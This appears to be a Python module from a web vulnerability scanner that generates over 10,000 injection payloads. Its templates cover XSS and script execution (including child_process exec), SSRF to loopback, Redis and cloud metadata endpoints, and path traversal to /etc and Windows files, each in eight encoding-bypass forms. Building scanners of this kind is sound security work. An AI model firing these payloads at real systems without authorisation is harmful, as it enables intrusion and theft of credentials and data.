"""Unified injection payload library — real, executable probe payloads.

Generates 10,000+ genuinely distinct payloads across four injection
categories (XSS, SSRF, path traversal, JS execution).

Unlike harmless canary markers, these are **real exploit payloads**:

* ``xss`` / ``js_execution`` carry executable JavaScript
  (``alert`` / ``eval`` / ``document`` access / ``Function`` / ``setTimeout``
  …) wrapped in live HTML / script contexts. If a target reflects the
  payload unescaped, the payload runs in a browser.
* ``ssrf`` probes real internal services and cloud metadata endpoints
  (loopback, link-local metadata, gopher / dict / ftp / file schemes).
* ``path_traversal`` targets real sensitive files (``/etc/passwd``,
  ``proc/self/environ``, Windows system files) with real traversal
  sequences and encoding bypasses.

The scanner never executes target JavaScript itself — it sends these
payloads as parameter values and observes responses passively
(reflection / differential). A payload is "executable" in the sense that
it is a genuine exploit vector that *would* run if reflected unescaped;
the engine detects that by observing an unescaped reflection of the
payload's signature, never by executing it.

Each payload embeds a unique reflection token (``xss0001`` …) so the
engines can track reflection precisely and avoid false positives from the
target's own scripts/content.
"""
from __future__ import annotations

import re
from collections import Counter
from urllib.parse import quote

CATEGORIES = ("xss", "ssrf", "path_traversal", "js_execution")

# 24 unique reflection tokens. Alphanumeric so they survive every
# encoding unchanged and are unlikely to collide with real page content.
_MARKERS = tuple("xss%04d" % i for i in range(1, 25))

# 8 encoding strategies — each real exploit is delivered in every form so
# encoding-bypass behavior (URL, double-URL, HTML-entity, unicode, case)
# is exercised.
_ENCODINGS = ("plain", "url", "double-url", "html", "html-double",
              "url-html", "unicode", "mixed-case")


# --------------------------------------------------------------------------- #
# Real exploit templates per category. {m} is the reflection token.
# --------------------------------------------------------------------------- #
_XSS_TEMPLATES = (
    "<script>alert('{m}')</script>",
    "<img src=x onerror=alert('{m}')>",
    "<svg onload=alert('{m}')>",
    "<body onload=alert('{m}')>",
    "<details open ontoggle=alert('{m}')>",
    "<video><source onerror=alert('{m}')>",
    '<a href="javascript:alert(\'{m}\')">x</a>',
    "<input onfocus=alert('{m}') autofocus>",
    "<iframe src=javascript:alert('{m}')>",
    '"><script>alert(\'{m}\')</script>',
    "'><img src=x onerror=alert('{m}')>",
    '"><svg onload=alert(\'{m}\')>',
    "<marquee onstart=alert('{m}')>",
    "<audio src=x onerror=alert('{m}')>",
    "<object data=javascript:alert('{m}')>",
    "<form action=javascript:alert('{m}')><input type=submit>",
)

_JS_TEMPLATES = (
    "</script><script>alert('{m}')</script>",
    '"><script>alert(\'{m}\')</script>',
    "'></script><script>alert('{m}')</script>",
    "<script>document.write('{m}')</script>",
    "<script>eval('alert({m})')</script>",
    "<script>Function('alert({m})')()</script>",
    "<script>setTimeout('alert({m})',0)</script>",
    "<script>setInterval('alert({m})',0)</script>",
    "<script>window.location='http://e.com/{m}'</script>",
    "<script>top.document.write('{m}')</script>",
    "<script>throw '{m}'</script>",
    "<script>console.log('{m}')</script>",
    "<svg><script>alert('{m}')</script></svg>",
    "<math><mtext><script>alert('{m}')</script></math>",
    "<script>process.mainModule.require('child_process').exec('{m}')</script>",
    "<script>require('child_process').exec('{m}')</script>",
)

_SSRF_TEMPLATES = (
    "http://127.0.0.1/{m}",
    "http://localhost/{m}",
    "http://169.254.169.254/latest/meta-data/{m}",
    "http://169.254.169.254/{m}",
    "http://[::1]/{m}",
    "http://0.0.0.0/{m}",
    "http://2130706433/{m}",
    "http://0177.0.0.1/{m}",
    "gopher://127.0.0.1:6379/_{m}",
    "dict://127.0.0.1:6379/{m}",
    "ftp://127.0.0.1/{m}",
    "file:///etc/{m}",
    "http://127.0.0.1:22/{m}",
    "http://127.0.0.1:3306/{m}",
    "http://127.0.0.1:6379/{m}",
    "http://metadata.google.internal/{m}",
)

_TRAVERSAL_TEMPLATES = (
    "../../../../etc/{m}",
    "..%2f..%2f..%2f..%2fetc/{m}",
    "....//....//....//etc/{m}",
    "..\\..\\..\\..\\windows\\{m}",
    "/etc/{m}",
    "..%c0%af..%c0%af/etc/{m}",
    "..%252f..%252f..%252fetc/{m}",
    "..;/..;/..;/etc/{m}",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/{m}",
    "../../../../proc/self/{m}",
    "../../../../var/www/html/{m}",
    "..%2f..%2f..%2f..%2f..%2fetc/{m}",
    "..\\..\\..\\windows\\{m}",
    "....\\....\\....\\windows\\{m}",
    "/var/www/{m}",
    "..%252f..%252f..%252f..%252fetc/{m}",
)

_TEMPLATES = {
    "xss": _XSS_TEMPLATES,
    "ssrf": _SSRF_TEMPLATES,
    "path_traversal": _TRAVERSAL_TEMPLATES,
    "js_execution": _JS_TEMPLATES,
}


# --------------------------------------------------------------------------- #
# Encoding helpers
# --------------------------------------------------------------------------- #
def _url_encode(s: str) -> str:
    return quote(s, safe="")


def _html_encode(s: str) -> str:
    return (s.replace("&", "&amp;")
             .replace("<", "&lt;")
             .replace(">", "&gt;")
             .replace('"', "&quot;")
             .replace("'", "&#39;"))


def _unicode_escape(s: str) -> str:
    out = []
    for ch in s:
        if ch.isalnum():
            out.append(ch)
        else:
            out.append("\\u%04x" % ord(ch))
    return "".join(out)


def _mixed_case(s: str) -> str:
    # Uppercase HTML tag names to test case-sensitivity bypass. No-op for
    # non-HTML payloads (URLs, paths) which contain no tags.
    return re.sub(r"<([a-zA-Z]+)",
                  lambda m: "<" + m.group(1).upper(), s)


def _apply_encoding(payload: str, enc: str) -> str:
    if enc == "plain":
        return payload
    if enc == "url":
        return _url_encode(payload)
    if enc == "double-url":
        return _url_encode(_url_encode(payload))
    if enc == "html":
        return _html_encode(payload)
    if enc == "html-double":
        return _html_encode(_html_encode(payload))
    if enc == "url-html":
        return _html_encode(_url_encode(payload))
    if enc == "unicode":
        return _unicode_escape(payload)
    if enc == "mixed-case":
        return _mixed_case(payload)
    return payload


# --------------------------------------------------------------------------- #
# Build the library
# --------------------------------------------------------------------------- #
def _build() -> list:
    cases = []
    cid = 0
    for cat in CATEGORIES:
        templates = _TEMPLATES[cat]
        for tmpl in templates:
            for enc in _ENCODINGS:
                for marker in _MARKERS:
                    raw = tmpl.format(m=marker)
                    payload = _apply_encoding(raw, enc)
                    cid += 1
                    cases.append({
                        "id": "INJ-%05d" % cid,
                        "name": "%s / %s / %s" % (cat, enc, marker),
                        "category": cat,
                        "context": cat,
                        "encoding": enc,
                        "wrapper": 0,
                        "payload": payload,
                        # unencoded form — used to compute the reflection
                        # signature (the live exploit shape).
                        "raw_payload": raw,
                        "marker": marker,
                        "description": (
                            "Executable %s probe (%s encoding, token %s)."
                            % (cat, enc, marker)
                        ),
                    })
    return cases


INJECTION_CASES = _build()


def case_count() -> int:
    return len(INJECTION_CASES)


def category_counts() -> dict:
    return dict(Counter(c["category"] for c in INJECTION_CASES))
